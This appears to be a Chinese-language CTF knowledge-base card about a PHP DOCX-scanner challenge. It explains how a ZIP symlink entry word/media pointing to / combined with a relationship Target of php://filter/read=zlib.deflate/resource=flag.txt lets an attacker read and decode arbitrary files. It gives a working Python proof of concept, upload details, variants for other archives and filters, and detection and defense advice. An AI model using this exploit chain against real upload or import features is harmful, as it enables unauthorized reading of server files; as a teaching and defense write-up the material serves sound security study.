---
id: ctf-web-docx-zip-symlink-php-filter-zlib-flag-read
title: DOCX 扫描器 ZIP 软链接 word/media→/ 配合 php://filter zlib.deflate：chdir 进软链接后读 flag.txt 并由 zlib_decode 还原
type: scenario
domain: web
path: web/generic/file-upload
technique: docx-symlink-media-php-filter-zlib-read
tags:
- ctf
- php
- file-upload
- zip
- symlink
- php-filter
- zlib
- open-basedir
- arbitrary-read
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1064
  verified_at: '2026-12-11T13:13:41+08:00'
  notes: 按编排方修正后domain=web、path=web/generic/file-upload核对；已对照原文与8图：ZipArchive校验、unzip word/media*、chdir进软链接、open_basedir .、document.xml.rels Target经substr(media/)后file_get_contents+zlib_decode，图8扫描结果Hidden Messages显示flag{aahh}，均与卡片一致；软链接attrs与原文2716663808等价；无来源URL泄漏；CTF题无版本
url: /docs/web/generic/file-upload/ctf-web-docx-zip-symlink-php-filter-zlib-flag-read/
draft: false
kb_aliases:
- zStego
- docx 软链接读文件
- word/media 符号链接
- php://filter/read=zlib.deflate
- zlib_decode 输出还原
- docx 关系表 Target 注入
- open_basedir 相对路径
---

## 一句话结论

Word 文档扫描器把上传的 docx 当 ZIP 解压 `word/media*` 到临时目录、随后 `chdir("$tmpDir/word/media")` 并设置 `open_basedir='.'`，再按 `document.xml.rels` 里的 image Target 去 `file_get_contents` 并 `zlib_decode`；攻击者构造 ZIP 使 `word/media` 是指向 `/` 的软链接、Target 写 `media/php://filter/read=zlib.deflate/resource=flag.txt`，解压后工作目录变成 `/`，读取 flag.txt 时经 zlib.deflate 过滤器压缩、应用再 zlib_decode 还原，flag 作为“Hidden Messages”返回。

## 原理

- **解析流程**：上传文件先 `ZipArchive::open` 并 `locateName(document.xml.rels)` 验证是“Word 文档”；`simplexml_load_string` 解析关系表；`mktemp -d` 建临时目录后 `shell_exec("unzip $zipFilename \"word/media*\" -d \"$tmpDir\"")`。
- **软链接被保留**：ZIP 条目 `word/media` 若带符号链接属性，Info-ZIP `unzip` 在 Linux 上会按链接还原（不需要额外参数）。解压后 `$tmpDir/word/media` 即一个指向 `/` 的软链接。
- **chdir 跟随软链接**：`chdir("$tmpDir/word/media")` 解析软链接进入 `/`，进程工作目录变为根目录；`ini_set('open_basedir', '.')` 中的 `.` 相对当前工作目录，因此 `/` 及其子路径都在允许范围。
- **关系表驱动的读取**：遍历 `Relationship` 中 Type 为 image 的项，Target 必须以 `media/` 开头，`$filename = substr(Target, 6)` 去掉 `media/` 前缀后作为文件名传给 `file_get_contents`。攻击者把 Target 设为 `media/php://filter/read=zlib.deflate/resource=flag.txt`，filename 即 `php://filter/read=zlib.deflate/resource=flag.txt`。
- **相对路径命中根目录 flag**：工作目录为 `/`，resource=`flag.txt` 解析为 `/flag.txt`；php://filter 的 zlib.deflate 把文件内容压缩后返回给 PHP。
- **为什么应用会“帮忙解密”**：代码对读到的内容执行 `@zlib_decode($file)` 并把结果放入 messages；zlib.deflate 产生的 zlib 流正好被 zlib_decode 解压回原文，于是页面展示 flag。攻击者不需要开放出网或回显文件原始内容。
- **边界**：`unzip` 未保留软链接、服务器禁用 symlink、open_basedir 设为绝对路径或禁止 `php://` 包装器时链失效；Target 必须以 `media/` 开头，但 `substr` 后仍是完整 URL/包装器。

## 触发条件

- 上传的归档由服务端解压，且解压工具保留 ZIP 内符号链接；
- 解压后应用 chdir 进入攻击者可影响的子目录（本例通过软链接把 chdir 目标变成 `/`）；
- 读取路径由上传内容（如 docx 关系表 Target）控制，且以相对路径 + open_basedir '.' 运行；
- PHP 允许 `php://filter`（默认允许）且目标文件可读。

## 利用步骤

1. 本地构造目录：`word/_rels/document.xml.rels` 写入 image 关系，Target 为 `media/php://filter/read=zlib.deflate/resource=flag.txt`。
2. 创建软链接 `word/media -> /`，用保留 symlink 的打包脚本生成 zip（ZipInfo.create_system=3、external_attr 标记符号链接，内容为链接目标 `/`）。
3. 以 Word 文档 Content-Type 上传到扫描接口（示例 `/upload.php`，字段名 `input`）。
4. 服务端解压后 `word/media` 指向 `/`，chdir 进入 `/`，按关系表读取 `php://filter/read=zlib.deflate/resource=flag.txt` 并 zlib_decode。
5. 响应页面的消息列表出现 flag（原文为 `flag{...}`）。

## PoC

```python
import os, zipfile

rels = """<?xml version='1.0' encoding='UTF-8'?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1"
    Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image"
    Target="media/php://filter/read=zlib.deflate/resource=flag.txt"/>
</Relationships>"""

os.makedirs('tmp/word/_rels', exist_ok=True)
open('tmp/word/_rels/document.xml.rels', 'w').write(rels)
if not os.path.islink('tmp/word/media'):
    os.symlink('/', 'tmp/word/media')

with zipfile.ZipFile('output.docx', 'w', zipfile.ZIP_DEFLATED) as z:
    z.write('tmp/word/_rels/document.xml.rels', 'word/_rels/document.xml.rels')
    info = zipfile.ZipInfo('word/media')
    info.create_system = 3                 # Unix
    info.external_attr = 0xA1FF0000        # S_IFLNK | 0777
    z.writestr(info, '/')                  # 链接目标

# 上传：requests.post(url, files={'input': ('output.docx', open('output.docx','rb'),
#   'application/vnd.openxmlformats-officedocument.wordprocessingml.document')})
```

```text
# 原文实测：扫描结果 Hidden Messages 中出现 flag{aahh}
```

## 变体与关联

- 软链接目标可换成任意目录，配合相对路径读取该目录下的文件；若想直接读文件而不经 zlib 包装，可让 Target 指向 `media/../../flag.txt`（chdir 到 `/` 后仍解析到 `/flag.txt`），但应用 zlib_decode 失败不会展示，故需要 `php://filter/read=zlib.deflate` 让解码成功。
- 其他 PHP 过滤器：`convert.base64-encode`、`string.rot13` 等可配合应用端对应的 decode 行为；也可用 `resource=php://filter/...` 套娃。
- 同类载体：docx/xlsx/pptx 的关系表、主题/插件包的 manifest、任何“解压后按元数据读取子文件”的导入功能。
- 与通用压缩包软链接读卡的区别：本卡把软链接用作 chdir 目标改变工作目录，并用 php://filter 满足应用自身的 zlib_decode，属于“软链接 + 过滤器 + 相对路径”组合链。

## 检测与防御

- 解压前拒绝归档内的符号链接/硬链接条目，或解压后校验路径仍在临时目录内（realpath 前缀检查）；不要 chdir 进入上传内容可影响的目录。
- 用绝对路径设置 open_basedir 到固定白名单目录，禁用不必要的 `php://filter` 链；读取文件时取 basename 并做白名单，禁止把关系表 Target 直接当路径。
- 用最小权限运行，flag/敏感文件不要放在应用可读的根目录。
- 检测：docx zip 中出现 `word/media` 软链接条目、Target 含 `php://filter`/`zlib.deflate`/`../`、上传后进程 cwd 异常变为 `/`、页面返回 “Hidden Messages” 类异常结果。
